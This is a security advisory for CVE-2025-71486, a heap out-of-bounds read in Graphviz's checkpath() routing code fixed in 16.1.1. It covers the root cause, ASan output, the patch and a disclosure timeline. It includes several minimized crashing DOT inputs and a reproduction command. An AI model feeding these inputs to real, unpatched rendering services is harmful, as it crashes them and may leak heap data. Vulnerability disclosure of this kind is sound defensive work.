# Graphviz: Heap Out-of-Bounds Read in `checkpath()` via Degenerate Routing Boxes

- **Advisory ID:** MCSAID-2025-023
- **CVE ID:** [CVE-2025-71486](https://www.cve.org/CVERecord?id=CVE-2025-71486)
- **Reported:** 2025-10-29
- **Published:** 2026-12-22
- **Severity:** Medium (CVSS 6.1 – CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:L/I:N/A:H)
- **CVSS 4.0:** 6.9 (CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:P/VC:L/VI:N/VA:H/SC:N/SI:N/SA:N)
- **Vulnerability type:** Heap out-of-bounds read leading to denial of service and limited information disclosure
- **Current state:** Fix released by vendor in Graphviz 16.1.1
- **Exploitation:** Easy, not seen in the wild
- **Software:** [Graphviz](https://gitlab.com/graphviz/graphviz)
- **CWE:** [CWE-125: Out-of-bounds Read](https://cwe.mitre.org/data/definitions/125.html)
- **Discovered by:** Vlatko Kosturjak of Marlink Cyber

---

## Summary

Graphviz before 16.1.1 contains a heap out-of-bounds read in the edge routing code shared by the layout engines. `checkpath()` (`lib/common/routespl.c`) first removes all degenerate boxes (boxes with almost zero width or height) from the list of boxes an edge is routed through, and then accesses the first and the last remaining box. If every box is degenerate, the list is empty and the "last box" index `boxn - 1` wraps around, so the function reads the 32 bytes located before the box array.

Crafted DOT files with extreme `fontsize` or node `height` values produce such box lists. The result is a crash of `dot` or of applications that use `libgvc`, or out-of-bounds heap contents being used as the bounds of the edge end point.

---

## Affected Versions

| Version | Status |
|---------|--------|
| Graphviz < 16.1.1 | Vulnerable |
| git master at commit `730974fb9ac4` (tested) | Vulnerable |
| Graphviz 16.1.1 and later | Fixed |

The CVE record lists all Graphviz versions before 16.1.1 as affected. Nine separate fuzzing reports end in this read and are tracked under this single CVE.

---

## Impact

An attacker who can get a crafted DOT file processed by the `dot` layout engine can make it read 32 bytes located before a heap allocation. This crashes the process when the memory is not accessible (denial of service). Otherwise the values are interpreted as a bounding box and the end point of the edge is clamped to them, so a limited amount of heap data may leak into the edge coordinates of the generated output. The issue does not write out of bounds.

---

## Exploitation

Exploitation requires that a victim, or an automated service, lays out an attacker-supplied graph with the `dot` layout engine (the default engine of the `dot` command). No special command-line options, privileges or configuration are needed. The smallest reproducer is 61 bytes long.

Typical exposure points are services and tools that render user-supplied DOT: documentation generators, wiki and issue-tracker plugins, CI pipelines, diagram-as-code tooling and any application that calls `gvLayout()`/`gvLayoutJobs()` from `libgvc` on untrusted input. We are not aware of exploitation in the wild.

---

## Details

### Root cause

`checkpath()` compacts the box array in place and updates the box count:

`lib/common/routespl.c` ([Graphviz 16.1.0, lines 635–649](https://gitlab.com/graphviz/graphviz/-/blob/16.1.0/lib/common/routespl.c#L635-L649)):

```c
static int checkpath(size_t boxn, boxf *boxes, path *thepath) {
    boxf *ba, *bb;
    int errs, l, r, d, u;

    /* remove degenerate boxes. */
    size_t i = 0;
    for (size_t bi = 0; bi < boxn; bi++) {
        if (fabs(boxes[bi].LL.y - boxes[bi].UR.y) < .01)
            continue;
        if (fabs(boxes[bi].LL.x - boxes[bi].UR.x) < .01)
            continue;
        boxes[i] = boxes[bi];
        i++;
    }
    boxn = i;
```

When all boxes are degenerate, `boxn` becomes `0`. The rest of the function assumes at least one box. Its loops over adjacent boxes do not run, and the final clamping of the path end point indexes the last box:

`lib/common/routespl.c` ([Graphviz 16.1.0, lines 746–754](https://gitlab.com/graphviz/graphviz/-/blob/16.1.0/lib/common/routespl.c#L746-L754)):

```c
    if (thepath->end.p.x < boxes[boxn - 1].LL.x
        || thepath->end.p.x > boxes[boxn - 1].UR.x
        || thepath->end.p.y < boxes[boxn - 1].LL.y
        || thepath->end.p.y > boxes[boxn - 1].UR.y) {
        thepath->end.p.x = fmax(thepath->end.p.x, boxes[boxn - 1].LL.x);
        thepath->end.p.x = fmin(thepath->end.p.x, boxes[boxn - 1].UR.x);
        thepath->end.p.y = fmax(thepath->end.p.y, boxes[boxn - 1].LL.y);
        thepath->end.p.y = fmin(thepath->end.p.y, boxes[boxn - 1].UR.y);
    }
```

`boxn` is a `size_t`, so `boxn - 1` wraps to `SIZE_MAX` and `boxes[boxn - 1]` addresses the `boxf` element immediately before the array.

### Proof of Concept

The issue was found by fuzzing the `dot` layout engine. The minimized crashing input (`crash_05.dot`, reported in [#2747](https://gitlab.com/graphviz/graphviz/-/issues/2747)):

```dot
graph{0--00000[0=0]1[height=100000000000000000]00000--1[0=0]}
```

The exact bytes of the input can be recreated from the base64 encoding attached to the report:

```bash
base64 -d > crash_05.dot <<'EOF'
Z3JhcGh7MC0tMDAwMDBbMD0wXTFbaGVpZ2h0PTEwMDAwMDAwMDAwMDAwMDAwMF0wMDAwMC0tMVsw
PTBdfQ==
EOF
```

Command used to reproduce (ASan build of `dot`):

```bash
ASAN_OPTIONS='abort_on_error=1:symbolize=1:detect_leaks=0' LSAN_OPTIONS='detect_leaks=0' /htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static -Kdot -Tdot /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_05.dot
```

### ASan output

```
=================================================================
==2018973==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x5260000000e0 at pc 0x60e4e7870ae0 bp 0x7ffce93597f0 sp 0x7ffce93597e0
READ of size 8 at 0x5260000000e0 thread T0
    #0 0x60e4e7870adf in checkpath /htp/graphviz/graphviz-git/lib/common/routespl.c:751
    #1 0x60e4e7870adf in routesplines_ /htp/graphviz/graphviz-git/lib/common/routespl.c:324
    #2 0x60e4e787489c in routesplines /htp/graphviz/graphviz-git/lib/common/routespl.c:604
    #3 0x60e4e76d7265 in make_regular_edge /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:1893
    #4 0x60e4e76d7265 in dot_splines_ /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:425
    #5 0x60e4e76e3e73 in dot_splines /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:485
    #6 0x60e4e76c3884 in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:327
    #7 0x60e4e76c4896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #8 0x60e4e76c4896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #9 0x60e4e77f8408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #10 0x60e4e76c1834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #11 0x7f6cca22a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #12 0x7f6cca22a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #13 0x60e4e76c1604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

0x5260000000e0 is located 32 bytes before 11616-byte region [0x526000000100,0x526000002e60)
allocated by thread T0 here:
    #0 0x7f6ccb0fd340 in calloc ../../../../src/libsanitizer/asan/asan_malloc_linux.cpp:77
    #1 0x60e4e76d13da in gv_calloc ../../lib/util/alloc.h:36
    #2 0x60e4e76d13da in dot_splines_ /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:335
    #3 0x60e4e76e3e73 in dot_splines /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:485
    #4 0x60e4e76c3884 in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:327
    #5 0x60e4e76c4896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #6 0x60e4e76c4896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #7 0x60e4e77f8408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #8 0x60e4e76c1834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #9 0x7f6cca22a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #10 0x7f6cca22a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #11 0x60e4e76c1604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

SUMMARY: AddressSanitizer: heap-buffer-overflow /htp/graphviz/graphviz-git/lib/common/routespl.c:751 in checkpath
==2018973==ABORTING
```

The read is 32 bytes before the box array, i.e. exactly one `boxf` (four `double` values) in front of it. The array is the routing scratch buffer allocated in `dot_splines_()`.

### Additional reproducers

The following reports are tracked under the same CVE record and are resolved by the same fix:

| Issue | ASan summary (as reported) |
|-------|----------------------------|
| [#2747](https://gitlab.com/graphviz/graphviz/-/issues/2747) | `heap-buffer-overflow lib/common/routespl.c:751 in checkpath` |
| [#2770](https://gitlab.com/graphviz/graphviz/-/issues/2770) | `heap-buffer-overflow lib/common/routespl.c:751 in checkpath` |
| [#2773](https://gitlab.com/graphviz/graphviz/-/issues/2773) | `heap-buffer-overflow lib/common/routespl.c:751 in checkpath` |
| [#2774](https://gitlab.com/graphviz/graphviz/-/issues/2774) | `heap-buffer-overflow lib/common/routespl.c:751 in checkpath` |
| [#2775](https://gitlab.com/graphviz/graphviz/-/issues/2775) | `heap-buffer-overflow lib/common/routespl.c:751 in checkpath` |
| [#2776](https://gitlab.com/graphviz/graphviz/-/issues/2776) | `heap-buffer-overflow lib/common/routespl.c:751 in checkpath` |
| [#2778](https://gitlab.com/graphviz/graphviz/-/issues/2778) | `heap-buffer-overflow lib/common/routespl.c:751 in checkpath` |
| [#2779](https://gitlab.com/graphviz/graphviz/-/issues/2779) | `heap-buffer-overflow lib/common/routespl.c:751 in checkpath` |
| [#2780](https://gitlab.com/graphviz/graphviz/-/issues/2780) | `heap-buffer-overflow lib/common/routespl.c:751 in checkpath` |

Input from [#2770](https://gitlab.com/graphviz/graphviz/-/issues/2770):

```dot
digraph{{{0[0=0][0=0]}[0=0]}[0=0]0->d0[0=0]d0->9[label=0fontsize=4000000000000000000]}
```

Input from [#2774](https://gitlab.com/graphviz/graphviz/-/issues/2774):

```dot
digraph{{{0[0=0][0=""][0=""]}[0=""]}[0=""0=0]0->Se0ffa00000d60e0db000000bf00fa0d0[0=0][0=0]Se0ffa00000d60e0db000000bf00fa0d0->a[fontsize=600000000000000000e=0label="0"0=0]}
```

Input from [#2779](https://gitlab.com/graphviz/graphviz/-/issues/2779):

```dot
digraph{0[0=0]{0[0=0]{0[]}}[0=0]d->Se0ffa00000d60e0db000000bf00fa0d0[]Se0ffa00000d60e0db000000bf00fa0d0->0[0=0label=0fontsize=600000000000000000]}
```

The input from #2780 additionally exposed a loop in the same routing code that could run without terminating; upstream bounded it separately in 16.1.1 ("There is now a limit on how many times control points for bounding boxes are refined, fixing what could previously be an infinite loop. #2780").

Build and test platform: Ubuntu 24.04.3, Graphviz git master (commit `730974fb9ac4`), `dot_static` built with `-fsanitize=address`. Line numbers in the sanitizer output refer to that commit and can differ from the release source excerpts shown above.

---

## Mitigations

The fix rejects a path for which no box with a non-zero area remains, before any box is accessed:

```diff
--- a/lib/common/routespl.c
+++ b/lib/common/routespl.c
@@ -648,6 +648,12 @@ static int checkpath(size_t boxn, boxf *boxes, path *thepath) {
     }
     boxn = i;
 
+    if (boxn == 0) {
+	agerrorf("in checkpath, all bounding boxes are below threshold\n");
+	printpath(thepath);
+	return 1;
+    }
+
     ba = &boxes[0];
     if (ba->LL.x > ba->UR.x || ba->LL.y > ba->UR.y) {
 	agerrorf("in checkpath, box 0 has LL coord > UR coord\n");
```

The 16.1.1 changelog lists it as: "If routing produces bounding boxes that all have close-to-zero area, `dot` exits with an error message instead of crashing. #2773, #2774, #2776, #2778".

- Upstream fix: [`94719107c677`](https://gitlab.com/graphviz/graphviz/-/commit/94719107c67731f8e12806c277623cb6d31a43ad) – common: reject paths based on solely degenerate boxes
- Released in [Graphviz 16.1.1](https://gitlab.com/graphviz/graphviz/-/releases/16.1.1) (2026-11-08)

---

## Recommendations

- Upgrade to Graphviz 16.1.1 or later, or backport the upstream fix listed above.
- Do not run unpatched versions of `dot` (or applications embedding `libgvc`) on DOT files from untrusted sources.
- Where untrusted graphs must be rendered (web services, documentation and CI pipelines, wiki or chat integrations), run the layout in a separate, sandboxed and resource-limited process so that a crash or memory corruption cannot affect the calling application.

---

## Timeline

- 2025-10-29 – Vulnerability reported to the Graphviz maintainers (GitLab issues #2747, #2770, #2773, #2774, #2775, #2776, #2778, #2779, #2780)
- 2026-09-19 – Fix committed upstream (`94719107`); issues #2773, #2774, #2776, #2778 closed
- 2026-09-28 – Issues #2747, #2770, #2775, #2779 closed
- 2026-11-02 – Issue #2780 closed
- 2026-11-08 – Graphviz 16.1.1 released with the fix
- 2026-12-17 – CVE-2025-71486 published (CNA: VulnCheck)
- 2026-12-22 – Public advisory released

---

## References

- GitLab issue: [#2747 – AddressSanitizer: heap-buffer-overflow lib/common/routespl.c:751 in checkpath](https://gitlab.com/graphviz/graphviz/-/issues/2747)
- GitLab issue: [#2770 – AddressSanitizer: heap-buffer-overflow lib/common/routespl.c:751 in checkpath](https://gitlab.com/graphviz/graphviz/-/issues/2770)
- GitLab issue: [#2773 – AddressSanitizer: heap-buffer-overflow lib/common/routespl.c:751 in checkpath](https://gitlab.com/graphviz/graphviz/-/issues/2773)
- GitLab issue: [#2774 – AddressSanitizer: heap-buffer-overflow lib/common/routespl.c:751 in checkpath](https://gitlab.com/graphviz/graphviz/-/issues/2774)
- GitLab issue: [#2775 – AddressSanitizer: heap-buffer-overflow lib/common/routespl.c:751 in checkpath](https://gitlab.com/graphviz/graphviz/-/issues/2775)
- GitLab issue: [#2776 – AddressSanitizer: heap-buffer-overflow lib/common/routespl.c:751 in checkpath](https://gitlab.com/graphviz/graphviz/-/issues/2776)
- GitLab issue: [#2778 – AddressSanitizer: heap-buffer-overflow lib/common/routespl.c:751 in checkpath](https://gitlab.com/graphviz/graphviz/-/issues/2778)
- GitLab issue: [#2779 – AddressSanitizer: heap-buffer-overflow lib/common/routespl.c:751 in checkpath](https://gitlab.com/graphviz/graphviz/-/issues/2779)
- GitLab issue: [#2780 – AddressSanitizer: heap-buffer-overflow lib/common/routespl.c:751 in checkpath](https://gitlab.com/graphviz/graphviz/-/issues/2780)
- Upstream fix: [common: reject paths based on solely degenerate boxes](https://gitlab.com/graphviz/graphviz/-/commit/94719107c67731f8e12806c277623cb6d31a43ad)
- Release: [Graphviz 16.1.1](https://gitlab.com/graphviz/graphviz/-/releases/16.1.1)
- CVE record: [CVE-2025-71486](https://www.cve.org/CVERecord?id=CVE-2025-71486)
- VulnCheck advisory: [Graphviz before 16.1.1 Heap Out-of-Bounds Read in checkpath via Degenerate Routing Boxes](https://www.vulncheck.com/advisories/graphviz-before-16.1.1-heap-out-of-bounds-read-in-checkpath-via-degenerate-routing-boxes)
- Marlink Cyber Security Advisory: [MCSAID-2025-023](https://github.com/marlinkcyber/advisories/blob/main/advisories/MCSAID-2025-023-graphviz-heap-out-of-bounds-read-checkpath.md)
- Software: [Graphviz](https://gitlab.com/graphviz/graphviz)
